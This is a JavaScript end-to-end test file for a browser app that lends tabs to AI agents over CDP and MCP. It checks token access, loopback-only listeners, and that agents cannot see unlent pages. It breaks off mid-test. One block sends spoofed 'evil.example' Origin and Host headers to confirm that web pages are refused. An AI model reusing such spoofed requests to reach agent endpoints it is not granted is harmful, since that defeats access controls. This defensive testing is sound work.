// End-to-end checks of agents, in the real app and real Chromium: what an agent can reach and
// what it can't, from this Mac (a token; CDP and MCP on 127.0.0.1) and from another machine (the
// bulkhead-connect helper, run here as the separate program it is, over pinned TLS).
//
// The unit tests prove the rules on a fake engine. These prove that the real browser keeps
// them: that a lent page is the same page in the same identity, that an agent's connection
// shows it nothing else, that Return and the kill switch cut it off, that your input and the
// agent's don't mix, and that what an agent writes is only ever drawn as plain text.
//
// Called from run.mjs with that file's helpers. It has its own config and its own app.

import { spawn } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import tls from 'node:tls';
import { WebSocket } from 'ws';
import { png } from './site.mjs';
import { encodeFrame, FrameReader } from '../../src/link/frames.ts';
import { createIdentity } from '../../src/link/identity.ts';
import { LINK_PROTOCOL } from '../../src/link/protocol.ts';

/* ---------- an agent's side of the wire ---------- */

// One request with exactly the headers given (a Host of the caller's choosing included).
function request(port, method, urlPath, headers = {}, body) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port, method, path: urlPath, headers: { host: `127.0.0.1:${port}`, ...headers, ...(body !== undefined ? { 'content-length': String(Buffer.byteLength(body)) } : {}) }, agent: false }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => {
        const text = Buffer.concat(chunks).toString('utf8');
        let json = null;
        try {
          json = JSON.parse(text);
        } catch {}
        resolve({ status: res.statusCode ?? 0, headers: res.headers, text, json });
      });
    });
    req.on('error', reject);
    req.setTimeout(15000, () => req.destroy(new Error(`${method} ${urlPath} took too long`)));
    req.end(body);
  });
}

// An MCP client, as an agent's would be: it keeps the conversation it is given.
function mcpClient(port, token) {
  let session;
  let id = 0;
  const post = async (body) => {
    const out = await request(port, 'POST', '/mcp', { authorization: `Bearer ${token}`, 'content-type': 'application/json', ...(session ? { 'mcp-session-id': session } : {}) }, JSON.stringify(body));
    if (typeof out.headers['mcp-session-id'] === 'string') session = out.headers['mcp-session-id'];
    return out;
  };
  return {
    post,
    session: () => session,
    init: () => post({ jsonrpc: '2.0', id: ++id, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'e2e', version: '1' } } }),
    tools: async () => (await post({ jsonrpc: '2.0', id: ++id, method: 'tools/list' })).json?.result?.tools ?? [],
    async call(name, args = {}) {
      const out = await post({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name, arguments: args } });
      const content = out.json?.result?.content ?? [];
      return { text: content.find((c) => c.type === 'text')?.text ?? '', image: content.some((c) => c.type === 'image'), isError: out.json?.result?.isError === true, status: out.status, error: out.json?.error ?? null };
    },
  };
}

const nap = (ms) => new Promise((r) => setTimeout(r, ms));

// A CDP client over a WebSocket. Rejects with the status when it isn't let in. An answer is
// the whole message: `result`, or `error`; `gone` when the connection closed first.
function cdpConnect(url, headers = {}) {
  return new Promise((resolve, reject) => {
    const ws = new WebSocket(url, { headers, perMessageDeflate: false });
    const events = [];
    const waiting = new Map();
    let seq = 0;
    let open = false;
    const closed = new Promise((done) =>
      ws.once('close', (code, reason) => {
        for (const answer of waiting.values()) answer({ gone: true, error: { code: -1, message: 'the connection closed' } });
        waiting.clear();
        done({ code, reason: reason.toString('utf8'), at: Date.now() });
      }),
    );
    ws.on('message', (data) => {
      let msg;
      try {
        msg = JSON.parse(data.toString());
      } catch {
        return;
      }
      if (msg.id !== undefined && waiting.has(msg.id)) {
        waiting.get(msg.id)(msg);
        waiting.delete(msg.id);
      } else if (msg.method) events.push({ ...msg, at: Date.now() });
    });
    ws.once('unexpected-response', (_req, res) => {
      res.resume();
      reject(new Error(`status ${res.statusCode}`));
    });
    ws.once('error', (e) => {
      if (!open) reject(e);
    });
    ws.once('open', () => {
      open = true;
      const send = (method, params = {}, sessionId) =>
        new Promise((answer) => {
          const id = ++seq;
          waiting.set(id, answer);
          if (ws.readyState !== WebSocket.OPEN) {
            waiting.delete(id);
            return answer({ gone: true, error: { code: -1, message: 'the connection is closed' } });
          }
          ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
        });
      resolve({
        events,
        closed,
        isOpen: () => ws.readyState === WebSocket.OPEN,
        send,
        // The same, but an answer that never comes is "nothing" after a while.
        sendOrNothing: (method, params, sessionId, ms = 3000) => Promise.race([send(method, params, sessionId), nap(ms).then(() => ({ nothing: true }))]),
        // Something the agent is told, already or within a while. `pred` gets the event and
        // its place among all it has heard.
        event(pred, ms = 3000, what = 'an event') {
          return new Promise((found, missed) => {
            const started = Date.now();
            const look = () => {
              const at = events.findIndex((e, i) => pred(e, i));
              if (at >= 0) return found(events[at]);
              if (Date.now() - started > ms) return missed(new Error(`timed out waiting for ${what}`));
              setTimeout(look, 20);
            };
            look();
          });
        },
        // The value of an expression in a page, or why there is none.
        async value(sessionId, expression, extra = {}) {
          const r = await send('Runtime.evaluate', { expression, returnByValue: true, ...extra }, sessionId);
          if (r.error) return { refused: r.error.message };
          if (r.result.exceptionDetails) return { thrown: String(r.result.exceptionDetails.exception?.description ?? r.result.exceptionDetails.text) };
          return { value: r.result.result.value };
        },
        close: () => ws.terminate(),
      });
    });
  });
}

// Evaluated in a page: how many frames it draws in a second, and whether it counts as shown and
// as the page in front. A page that isn't being drawn gets none, or one.
const FRAMES = `new Promise((done) => { let n = 0; let stop = false; const tick = () => { n += 1; if (!stop) requestAnimationFrame(tick); }; requestAnimationFrame(tick); setTimeout(() => { stop = true; done(JSON.stringify({ frames: n, visible: document.visibilityState, focus: document.hasFocus() })); }, 1000); })`;
const framesOf = async (c, sessionId) => {
  const r = await Promise.race([c.value(sessionId, FRAMES, { awaitPromise: true }), nap(6000).then(() => ({ nothing: true }))]);
  try {
    return JSON.parse(r.value);
  } catch {
    return { frames: -1, ...r };
  }
};

// How large a PNG is, from its header.
const pngSize = (buf) => (buf.length > 24 && buf.toString('latin1', 1, 4) === 'PNG' ? { width: buf.readUInt32BE(16), height: buf.readUInt32BE(20) } : null);

// Refused by Bulkhead, and saying so: not an error of the page's or of the protocol's.
const refused = (r) => Boolean(r && r.error && /Bulkhead/.test(String(r.error.message)));

// Whether something accepts a connection at an address.
function accepts(host, port) {
  return new Promise((resolve) => {
    const sock = net.connect({ host, port });
    const done = (yes) => {
      sock.destroy();
      resolve(yes);
    };
    sock.once('connect', () => done(true));
    sock.once('error', () => done(false));
    sock.setTimeout(1500, () => done(false));
  });
}

// What a TLS client that isn't the helper gets from the listener for other machines. With
// `say`, it sends that as soon as TLS is up. What it hears is kept, as bytes and as messages.
function tlsKnock(port, options = {}, say = null) {
  return new Promise((resolve) => {
    let heard = 0;
    let secure = false;
    let protocol = null;
    const frames = [];
    const reader = new FrameReader(1024 * 1024);
    const sock = tls.connect({ host: '127.0.0.1', port, rejectUnauthorized: false, ...options });
    const done = (how) => {
      sock.destroy();
      resolve({ how, secure, heard, protocol, frames });
    };
    // A TLS 1.3 client has finished its side before the server has looked at its certificate,
    // so "secure" here says nothing about being let in. What it hears afterwards does.
    sock.once('secureConnect', () => {
      secure = true;
      protocol = sock.getProtocol();
      if (say) sock.write(say);
    });
    sock.on('data', (c) => {
      heard += c.length;
      try {
        frames.push(...reader.push(c));
      } catch {}
    });
    sock.once('error', (e) => done(`error ${e.code ?? e.message}`));
    sock.once('close', () => done('closed'));
    sock.setTimeout(6000, () => done('still open'));
  });
}

/* ---------- the config and the folders ---------- */

function setup(site, { FIX, idFromPublicKey }) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bulkhead-e2e-agents-'));
  // The fixture extension, in every space. Its content script runs in every page of the test
  // site, in a world of its own in the page, as a password manager's does.
  const der = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 }).publicKey.export({ type: 'spki', format: 'der' });
  const id = idFromPublicKey(der);
  const ext = path.join(dir, 'ext');
  fs.cpSync(path.join(FIX, 'ext'), ext, { recursive: true });
  const manifest = JSON.parse(fs.readFileSync(path.join(ext, 'manifest.base.json'), 'utf8'));
  manifest.key = der.toString('base64');
  fs.writeFileSync(path.join(ext, 'manifest.json'), JSON.stringify(manifest, null, 2));
  fs.rmSync(path.join(ext, 'manifest.base.json'));
  fs.mkdirSync(path.join(ext, 'icons'));
  fs.writeFileSync(path.join(ext, 'icons', 'app_icon-locked-32.png'), png(200, 60, 60));
  fs.writeFileSync(path.join(ext, 'icons', 'app_icon-unlocked-32.png'), png(60, 180, 90));
  const hosts = path.join(dir, 'NativeMessagingHosts');
  fs.mkdirSync(hosts);
  fs.writeFileSync(path.join(hosts, 'com.bulkhead.echo.json'), JSON.stringify({ name: 'com.bulkhead.echo', description: 'test', type: 'stdio', path: path.join(FIX, 'host.cjs'), allowed_origins: [`chrome-extension://${id}/`] }));
  const lock = path.join(dir, 'lock');
  fs.writeFileSync(lock, 'locked');

  // Three spaces: Alpha sets no policy for agents; Bravo keeps what it lends to one site and
  // lets agents open tabs in its identity; Vault lends nothing. Four agents: two on this Mac
  // (one with a space of its own, one without) and two on another machine. The first rail
  // entry is one an older config had, for an agent: it is dropped.
  const config = path.join(dir, 'config', 'bulkhead.config.yaml');
  fs.mkdirSync(path.dirname(config));
  fs.writeFileSync(
    config,
    `# Test config for agents.
version: 1
defaults:
  lifecycle: { apps: always_awake, tabs: always_awake }
  space_sleep_after: never
site_rules: []
extensions:
  - { id: ext-fixture, name: Fixture, mode: carry_along, path: ${JSON.stringify(ext)} }
rail:
  - agent: ag-claude
  - spaces: [sp-alpha, sp-bravo, sp-vault]
spaces:
  - id: sp-alpha
    name: Alpha
    color: "#46b98f"
    apps:
      - { id: app-long, name: Long, url: "${site}/long", mode: follow }
    app_groups:
      - id: grp-ops
        name: Ops
        apps:
          - { id: app-acct, name: Account, url: "${site}/account", mode: return }
          - { id: app-p1, name: PageOne, url: "${site}/p1", mode: return }
  - id: sp-bravo
    name: Bravo
    color: "#e27c6b"
    downloads: "${path.join(dir, 'bravo-files')}"
    agent: { navigation: ["127.0.0.1"], new_tabs_in_space_identity: true, record: true }
  - id: sp-vault
    name: Vault
    color: "#818c97"
    agent: { allow_warp: false }
agents:
  - { id: ag-claude, name: Claude, color: "#b18cf0" }
  - { id: ag-codex, name: Codex, color: "#67b7cc", own_identity: false }
  - { id: ag-atlas, name: Atlas, color: "#e2a84f", connect: [remote], machine: remote host }
  - { id: ag-nightly, name: Nightly, color: "#d672b2", connect: [remote], machine: remote host }
`,
  );
  return { dir, id, ext, hosts, lock, config, echoLog: path.join(dir, 'echo.jsonl'), userData: path.join(dir, 'user-data'), home: path.join(dir, 'agent-machine') };
}

/* ---------- the checks ---------- */

export async function agentChecks(h) {
  const { site, App, check, skip, waitFor, attempt, freePort, listening, screenLocked, ROOT } = h;
  const env = setup(site.url, h);
  fs.mkdirSync(env.home, { recursive: true });
  // The same server under its other name: to a browser, another site.
  const other = site.url.replace('127.0.0.1', 'localhost');
  let localPort = await freePort();
  const remotePort = await freePort();
  const helperPort = await freePort();
  // The waits around agents run short: a line every 0.9 s, 2.5 s for an agent on another
  // machine to turn up, 1.2 s for a stranger to say its pairing code.
  // The waits are shortened, within what the helper expects of Bulkhead: it tries again every
  // three seconds, so a grant must wait longer than that for it; and it takes a connection that
  // is kept two seconds and then dropped for "Bulkhead doesn't know this key", so a stranger's
  // must be kept that long.
  // Bulkhead listens for other machines only on the networks chosen under MCP Listen On. Here
  // this Mac's own loopback address is said to be its address on Tailscale, so that the test
  // listens on no real network.
  const flags = [`--agent-port=${localPort}`, `--remote-port=${remotePort}`, '--test-networks=tailscale:127.0.0.1', '--agent-line-ms=900', '--agent-grace-ms=5000', '--pair-wait-ms=2600', '--agent-dialog-ms=1500', '--host-resolver-rules=MAP cdn-a.app-assets.test 127.0.0.1, MAP cdn-b.app-assets.test 127.0.0.1'];
  let app = await new App(env).start(flags);
  const clients = [];
  const helpers = [];
  process.on('exit', () => {
    for (const p of helpers) p.kill('SIGKILL');
  });

  const state = () => app.state();
  const agents = () => app.ctl('agents');
  const lent = async () => (await agents()).grants.filter((g) => g.kind !== 'own');
  const dom = (js) => app.shell(js);
  const logText = () => {
    try {
      return fs.readFileSync(path.join(env.userData, 'logs', 'bulkhead.log'), 'utf8');
    } catch {
      return '';
    }
  };
  const who = (id) => app.page(id, 'document.getElementById("who")?.textContent ?? ""');
  const inSpace = async (space) => {
    await app.command({ type: 'select-space', id: space });
    await waitFor(async () => (await state()).activeSpace === space && !(await state()).shell.watch, 4000, `${space} to be the space in front`);
  };
  const openTab = async (space, url, part) => {
    await inSpace(space);
    await app.command({ type: 'new-tab', url });
    return app.activeAt(part);
  };
  // Lends something the way the sheet's Lend button does, and waits until it is lent.
  const lend = async (what, id, agent, extra = {}) => {
    await app.command({ type: 'warp', what, id, agent, ...extra });
    return waitFor(async () => (await lent()).find((g) => g.agent === agent && (what === 'tab' ? g.items.includes(id) : g.kind === what)), 5000, `${id} to be lent to ${agent}`);
  };
  const allBack = async () => {
    await app.command({ type: 'return-all' });
    await waitFor(async () => (await lent()).length === 0, 5000, 'everything to come back');
  };
  const connect = async (port, token) => {
    const c = await cdpConnect(`ws://127.0.0.1:${port}/agent/${token}/devtools/browser/bulkhead`);
    clients.push(c);
    return c;
  };
  const targets = async (c) => (await c.send('Target.getTargets')).result?.targetInfos ?? [];
  // A session on a page, by a part of its address.
  const attachTo = async (c, part) => {
    const t = (await targets(c)).find((x) => x.url.includes(part));
    if (!t) throw new Error(`the agent has no page at ${part}`);
    const r = await c.send('Target.attachToTarget', { targetId: t.targetId, flatten: true });
    if (!r.result?.sessionId) throw new Error(`no session on ${part}: ${JSON.stringify(r.error)}`);
    return { sessionId: r.result.sessionId, targetId: t.targetId, info: t };
  };
  // Where something is on a page, for a click as a person would make it.
  const centreOf = (id, selector) => app.page(id, `(() => { const r = document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect(); return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2) }; })()`);
  const clickAt = async (c, sessionId, at) => {
    const a = await c.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: at.x, y: at.y, button: 'left', buttons: 1, clickCount: 1 }, sessionId);
    const b = await c.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: at.x, y: at.y, button: 'left', buttons: 0, clickCount: 1 }, sessionId);
    return a.error ? a : b;
  };
  const sidOf = (name) => [...site.sessions].find(([, n]) => n === name)?.[0] ?? null;

  try {
    let s = await waitFor(async () => {
      const st = await state();
      return st.shell.space ? st : null;
    }, 15000, 'the first state');

    /* --- at rest: nothing listens, and the agent area and the agent line are where they belong --- */
    const rest = await agents();
    check('with no token and no pairing nothing listens for agents: not on this Mac, and not for other machines', rest.local === null && rest.remote === null && !(await listening(localPort)) && !(await listening(remotePort)), rest);
    const railOrder = await dom(`[...document.querySelector('.rail').children].map((c) => c.className.split(' ')[0])`);
    check('the agent area is the last thing on the rail, under the spaces', JSON.stringify(railOrder) === JSON.stringify(['rail-top', 'rail-scroll', 'agents', 'rail-foot']), railOrder);
    const rows = await dom(`[...document.querySelectorAll('.ag')].map((a) => [a.dataset.k, a.querySelector('.nm-t').textContent, a.querySelector('small').textContent, a.classList.contains('ag-empty')])`);
    check(
      'it lists every agent by the name the config gives it and says where each is; with nothing lent they are dimmed',
      JSON.stringify(rows) === JSON.stringify([['agent-ag-claude', 'Claude', 'on this Mac', true], ['agent-ag-codex', 'Codex', 'on this Mac', true], ['agent-ag-atlas', 'Atlas', 'Not paired', true], ['agent-ag-nightly', 'Nightly', 'Not paired', true]]),
      rows,
    );
    // Regression check: idle agents must sit inside the agent area under its header, never cover
    // the rail or steal clicks from spaces, the kill switch or Add space.
    const idleLayout = await dom(`(() => {
      const overlaps = (a, b) => a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
      const sec = document.querySelector('[data-k="agents"]');
      const hdr = sec?.querySelector('.ag-h');
      const ks = document.querySelector('[data-k="kill-switch"]');
      const add = document.querySelector('[data-k="add-space"]');
      const spaces = [...document.querySelectorAll('[data-k^="space-"]')];
      const ags = [...document.querySelectorAll('.ag')];
      if (!sec || !hdr || !ks || !add || spaces.length < 2 || ags.length === 0) return { ok: false, missing: true };
      const secR = sec.getBoundingClientRect();
      const hdrR = hdr.getBoundingClientRect();
      const ksR = ks.getBoundingClientRect();
      const addR = add.getBoundingClientRect();
      const spRects = spaces.map((el) => ({ k: el.dataset.k, r: el.getBoundingClientRect() }));
      const items = ags.map((ag) => {
        const r = ag.getBoundingClientRect();
        const row = ag.querySelector('.ag-row');
        return {
          k: ag.dataset.k,
          bareEmpty: ag.classList.contains('empty'),
          agEmpty: ag.classList.contains('ag-empty'),
          position: getComputedStyle(ag).position,
          rowOpacity: row ? Number(parseFloat(getComputedStyle(row).opacity).toFixed(2)) : null,
          nonZero: r.width > 0 && r.height > 0,
          belowHeader: r.top >= hdrR.bottom - 1,
          insideAgents: r.left >= secR.left - 1 && r.right <= secR.right + 1 && r.top >= secR.top - 1 && r.bottom <= secR.bottom + 1,
          overlapsSpace: spRects.some((sp) => overlaps(r, sp.r)),
          overlapsKill: overlaps(r, ksR),
          overlapsAdd: overlaps(r, addR),
        };
      });
      const hitOf = (sel) => {
        const el = document.querySelector(sel);
        if (!el) return { sel, hit: false, hitTag: null };
        const r = el.getBoundingClientRect();
        const at = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
        return { sel, hit: Boolean(at && el.contains(at)), blockedByAgent: Boolean(at?.closest('.ag')), hitK: at?.closest('[data-k]')?.getAttribute('data-k') ?? null };
      };
      const stageEmpty = document.querySelector('.stage-in > .empty');
      return {
        items,
        stageEmptyAbsolute: stageEmpty ? getComputedStyle(stageEmpty).position === 'absolute' : null,
        hits: {
          inactiveSpace: hitOf('[data-k="space-sp-bravo"]'),
          killSwitch: hitOf('[data-k="kill-switch"]'),
          addSpace: hitOf('[data-k="add-space"]'),
        },
      };
    })()`);
    check(
      'idle agents stay inside the agent area under the Agents header without overlapping spaces, the kill switch or Add space',
      Array.isArray(idleLayout?.items) &&
        idleLayout.items.length === 4 &&
        idleLayout.items.every((i) => !i.bareEmpty && i.agEmpty && i.position !== 'absolute' && i.rowOpacity !== null && i.rowOpacity <= 0.65 && i.nonZero && i.belowHeader && i.insideAgents && !i.overlapsSpace && !i.overlapsKill && !i.overlapsAdd) &&
        idleLayout.stageEmptyAbsolute === true,
      idleLayout,
    );
    check(
      'with idle agents in the rail, pointer hit-testing reaches an inactive space, the kill switch and Add space',
      idleLayout?.hits?.inactiveSpace?.hit === true &&
        !idleLayout.hits.inactiveSpace.blockedByAgent &&
        idleLayout?.hits?.killSwitch?.hit === true &&
        !idleLayout.hits.killSwitch.blockedByAgent &&
        idleLayout?.hits?.addSpace?.hit === true &&
        !idleLayout.hits.addSpace.blockedByAgent,
      idleLayout?.hits,
    );
    const clickPoint = (sel) =>
      dom(`(() => {
        const el = document.querySelector(${JSON.stringify(sel)});
        const r = el.getBoundingClientRect();
        const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
        if (!hit) return null;
        hit.click();
        return hit.closest('[data-k]')?.getAttribute('data-k') ?? hit.tagName;
      })()`);
    const hitBravo = await clickPoint('[data-k="space-sp-bravo"]');
    const switchedToBravo = await waitFor(async () => (await state()).activeSpace === 'sp-bravo' && (await dom(`document.querySelector('.rail [aria-current="true"]')?.getAttribute('data-k') === 'space-sp-bravo'`)), 4000, 'clicking the inactive space at its centre to switch to Bravo').then(() => true, () => false);
    const hitAlpha = await clickPoint('[data-k="space-sp-alpha"]');
    const switchedBack = await waitFor(async () => (await state()).activeSpace === 'sp-alpha' && (await dom(`document.querySelector('.rail [aria-current="true"]')?.getAttribute('data-k') === 'space-sp-alpha'`)), 4000, 'clicking Alpha at its centre to switch back').then(() => true, () => false);
    check(
      'clicking an inactive space button at its centre actually switches spaces while idle agents are present',
      hitBravo === 'space-sp-bravo' && switchedToBravo && hitAlpha === 'space-sp-alpha' && switchedBack,
      { hitBravo, switchedToBravo, hitAlpha, switchedBack },
    );
    const railSpaces = s.shell.rail.flatMap((r) => (r.kind === 'separator' ? ['|'] : r.spaces.map((x) => x.name)));
    check("a rail entry for an agent, as an older config had, is dropped with a warning in the log", railSpaces.join(' ') === 'Alpha Bravo Vault' && /warning at rail\[0\]\.agent: the agent area is always at the bottom of the rail now; this entry is dropped/.test(logText()), railSpaces);
    // Rearranging moves spaces, and nothing goes below the agent area.
    await app.command({ type: 'arrange', on: true });
    await app.drag('[data-k="space-sp-alpha"]', '[data-k="agents"]');
    await app.drag('[data-k="space-sp-alpha"]', '[data-k="agent-ag-claude"]');
    const after = (await state()).shell.rail.flatMap((r) => (r.kind === 'separator' ? ['|'] : r.spaces.map((x) => x.name)));
    check("while rearranging, a space can't be dropped on or below the agent area", after.join(' ') === 'Alpha Bravo Vault' && (await lent()).length === 0 && (await state()).shell.warp === null, after);
    await app.command({ type: 'arrange', on: false });

    const lineBox = `(() => { const l = document.querySelector('[data-k="agent-line"]'); const t = document.querySelector('.tools'); if (!l || !t) return null; const a = l.getBoundingClientRect(); const b = t.getBoundingClientRect(); return { top: Math.round(a.top), right: Math.round(a.right), height: Math.round(a.height), under: a.top >= b.bottom - 1, atRight: Math.abs(a.right - b.right) < 24, empty: Boolean(l.querySelector('[data-k="agent-line-empty"]')), pills: l.querySelectorAll('.pill').length }; })()`;
    const line0 = await dom(lineBox);
    check('the agent line is there with no agent connected: top right, just under the toolbar\'s icons, with nothing on it', Boolean(line0) && line0.under && line0.atRight && line0.empty && line0.pills === 0 && line0.height === 48, line0);
    // Alpha's app bar holds a group, which makes the bar and its row a little taller; Bravo's
    // holds nothing. The line is measured once the window shows the other space, not before.
    const shown = (space) => app.seen(`document.querySelector('.rail [aria-current="true"]')?.getAttribute('data-k') === 'space-${space}'`, `the window to show ${space}`);
    const barHeight = () => dom(`Math.round(document.querySelector('.appbar').getBoundingClientRect().height)`);
    const bar0 = await barHeight();
    await inSpace('sp-bravo');
    await shown('sp-bravo');
    const line1 = await dom(lineBox);
    check('it is in the same place in every space, whatever the app bar there holds', Boolean(line1) && line1.top === line0.top && line1.right === line0.right && line1.height === line0.height, { alpha: line0, bravo: line1, appBarHeight: { alpha: bar0, bravo: await barHeight() } });
    await inSpace('sp-alpha');
    await shown('sp-alpha');

    /* --- pages to lend: alice in Alpha, bob in Bravo, and a tab in the space that lends nothing --- */
    const login = await openTab('sp-alpha', `${site.url}/login?name=alice`, '/account');
    await app.command({ type: 'navigate', input: `${site.url}/work` });
    const work = await app.activeAt('/work');
    const spare = await openTab('sp-alpha', `${site.url}/long`, '/long');
    await openTab('sp-bravo', `${site.url}/login?name=bob`, '/account');
    await app.command({ type: 'navigate', input: `${site.url}/work` });
    const bwork = await app.activeAt('/work');
    const vtab = await openTab('sp-vault', `${site.url}/account`, '/account');
    await inSpace('sp-alpha');
    check('(the pages to lend: alice in Alpha, bob in Bravo, each in its own space)', work.id === login.id && (await who(work.id)) === 'Signed in as alice' && (await who(bwork.id)) === 'Signed in as bob' && work.partition !== bwork.partition, [work.partition, bwork.partition]);
    const aliceSid = sidOf('alice');
    const bobSid = sidOf('bob');

    /* --- an agent on this Mac: a token, and with it a listener on 127.0.0.1 only --- */
    const claude = await app.ctl('agentToken', { agent: 'ag-claude' });
    const up = await agents();
    check('a token for an agent on this Mac opens a listener on 127.0.0.1, and only there', /^bhl1_[A-Za-z0-9_-]{40,}$/.test(claude.token ?? '') && claude.port === localPort && up.local?.host === '127.0.0.1' && up.local.port === localPort && (await listening(localPort)) && up.remote === null && !(await listening(remotePort)), { claude: { ...claude, token: 'x' }, local: up.local, remote: up.remote });
    const lan = Object.values(os.networkInterfaces()).flat().find((i) => i && i.family === 'IPv4' && !i.internal)?.address;
    if (lan) check("it isn't reachable at this Mac's address on the network", (await accepts(lan, localPort)) === false, lan);
    else skip("it isn't reachable at this Mac's address on the network", 'this Mac has no network address right now');
    const paths = await app.ctl('paths');
    await waitFor(() => fs.readFileSync(paths.state, 'utf8').includes('ag-claude'), 4000, 'the token to be saved');
    const saved = fs.readFileSync(paths.state, 'utf8');
    check('the token is on disk only as a salted hash: the file that holds it could not be used to connect', !saved.includes(claude.token) && !saved.includes(claude.token.slice(5)) && /"tokens"/.test(saved) && (fs.statSync(paths.state).mode & 0o077) === 0, (fs.statSync(paths.state).mode & 0o777).toString(8));

    const none = await request(localPort, 'GET', '/json/version');
    const wrong = await request(localPort, 'GET', `/agent/${claude.token.slice(0, -4)}AAAA/json/version`);
    const right = await request(localPort, 'GET', `/agent/${claude.token}/json/version`);
    const header = await request(localPort, 'GET', '/json/version', { authorization: `Bearer ${claude.token}` });
    check('without the token, or with a wrong one, every address answers the same empty 404; with it the browser a client finds is Bulkhead', none.status === 404 && none.text === '' && wrong.status === 404 && wrong.text === '' && right.status === 200 && /^Bulkhead\//.test(right.json?.Browser ?? '') && String(right.json?.webSocketDebuggerUrl).startsWith(`ws://127.0.0.1:${localPort}/agent/`) && header.status === 200, { none: none.status, wrong: wrong.status, right: right.json });
    const fromPage = [];
    for (const extra of [{ origin: 'https://evil.example' }, { origin: 'null' }, { 'sec-fetch-site': 'cross-site' }, { 'sec-fetch-site': 'same-origin' }, { host: `evil.example:${localPort}` }, { host: 'evil.example' }]) {
      fromPage.push((await request(localPort, 'GET', `/agent/${claude.token}/json/version`, extra)).status);
      fromPage.push((await request(localPort, 'POST', '/mcp', { authorization: `Bearer ${claude.token}`, 'content-type': 'application/json', ...extra }, JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} }))).status);
    }
    const wsFromPage = await cdpConnect(`ws://127.0.0.1:${localPort}/agent/${claude.token}/devtools/browser/bulkhead`, { origin: 'https://evil.example' }).then(
      (c) => {
        c.close();
        return 'let in';
      },
      (e) => e.message,
    );
    check('a web page cannot use it, even with the token: a request that carries an Origin, that a browser marks as a page\'s, or that names another host is refused', fromPage.every((st) => st === 404) && wsFromPage === 'status 404', { fromPage, wsFromPage });
    const listed0 = await request(localPort, 'GET', `/agent/${claude.token}/json/list`);
    check('with nothing lent and no tab of its own, the agent\'s browser has no pages in it', listed0.status === 200 && JSON.stringify(listed0.json) === '[]', listed0.json);

    /* --- nothing of yours is the agent's until you lend it --- */
    const cc = await connect(localPort, claude.token);
    await cc.send('Target.setDiscoverTargets', { discover: true });
    const cm = mcpClient(localPort, claude.token);
    await cm.init();
    const workTarget = await app.ctl('targetId', { id: work.id });
    const spareTarget = await app.ctl('targetId', { id: spare.id });
    const bworkTarget = await app.ctl('targetId', { id: bwork.id });
    await attempt('an agent that holds nothing', async () => {
      const seen = await targets(cc);
      const tries = [];
      for (const targetId of [workTarget, spareTarget, bworkTarget, 'no-such-target']) {
        tries.push((await cc.send('Target.attachToTarget', { targetId, flatten: true })).error?.message ?? 'attached');
        tries.push((await cc.send('Target.getTargetInfo', { targetId })).error?.message ?? 'described');
        tries.push((await cc.send('Target.closeTarget', { targetId })).error?.message ?? 'closed');
      }
      check('an agent with a token and nothing lent sees no page of yours, and naming one by its real id gets the same answer as naming one that does not exist', seen.length === 0 && new Set(tries).size === 1 && !tries.includes('attached') && !tries.includes('described') && !tries.includes('closed'), { seen, tries: [...new Set(tries)] });
      const tabs = await cm.call('list_tabs');
      const snap = await cm.call('snapshot', { tab: work.id });
      const act = await cm.call('act', { tab: work.id, action: 'click', ref: 'e1' });
      const nav = await cm.call('navigate', { tab: spare.id, url: `${site.url}/p1` });
      check('the MCP tools say the same: it has no tabs, and one of yours named outright is not one it can read, act on or send anywhere', /You have no tabs/.test(tabs.text) && snap.isError && act.isError && nav.isError && !/alice/.test(snap.text + act.text + nav.text), { tabs: tabs.text, snap: snap.text, act: act.text, nav: nav.text });
      check("(your pages were not touched: still where they were, still signed in)", (await who(work.id)) === 'Signed in as alice' && (await state()).items.find((i) => i.id === spare.id).url.endsWith('/long'));
      const names = (await cm.tools()).map((t) => t.name).sort();
      check('the MCP server offers the eight tools, notify among them', JSON.stringify(names) === JSON.stringify(['act', 'hand_back', 'list_tabs', 'navigate', 'notify', 'request_user', 'set_status', 'snapshot']), names);
    });

    /* --- the agent's own tabs: its own identity, never yours --- */
    let ownSession = null;
    await attempt("an agent's own tab", async () => {
      const made = await cc.send('Target.createTarget', { url: `${site.url}/account` });
      const own = await app.item((i) => i.agent === 'ag-claude' && i.url.includes('/account') && i.state === 'awake', 8000, "the agent's own tab");
      await waitFor(async () => (await app.page(own.id, 'document.readyState')) === 'complete', 5000, 'its page to load');
      ownSession = await attachTo(cc, '/account');
      const seenAs = await cc.value(ownSession.sessionId, 'document.getElementById("who").textContent');
      check("a tab the agent opens is in the agent's own space: its own partition, where nobody is signed in", Boolean(made.result?.targetId) && own.spaceId !== 'sp-alpha' && own.partition !== work.partition && own.partition !== bwork.partition && /agent/.test(own.partition) && seenAs.value === 'Not signed in', { own, seenAs });
      // The agent signs in there as itself. Nothing of that reaches your spaces, or the reverse.
      await cc.send('Page.navigate', { url: `${site.url}/login?name=claudebot` }, ownSession.sessionId);
      await waitFor(async () => (await cc.value(ownSession.sessionId, 'document.getElementById("who")?.textContent')).value === 'Signed in as claudebot', 6000, 'the agent to be signed in, in its own space');
      const kept = await cc.value(ownSession.sessionId, 'localStorage.setItem("mine", "agent-only"); localStorage.getItem("kept")');
      await app.page(work.id, 'location.reload()');
      await waitFor(async () => (await app.page(work.id, 'document.readyState')) === 'complete' && (await who(work.id)) !== '', 6000, "Alpha's page to reload");
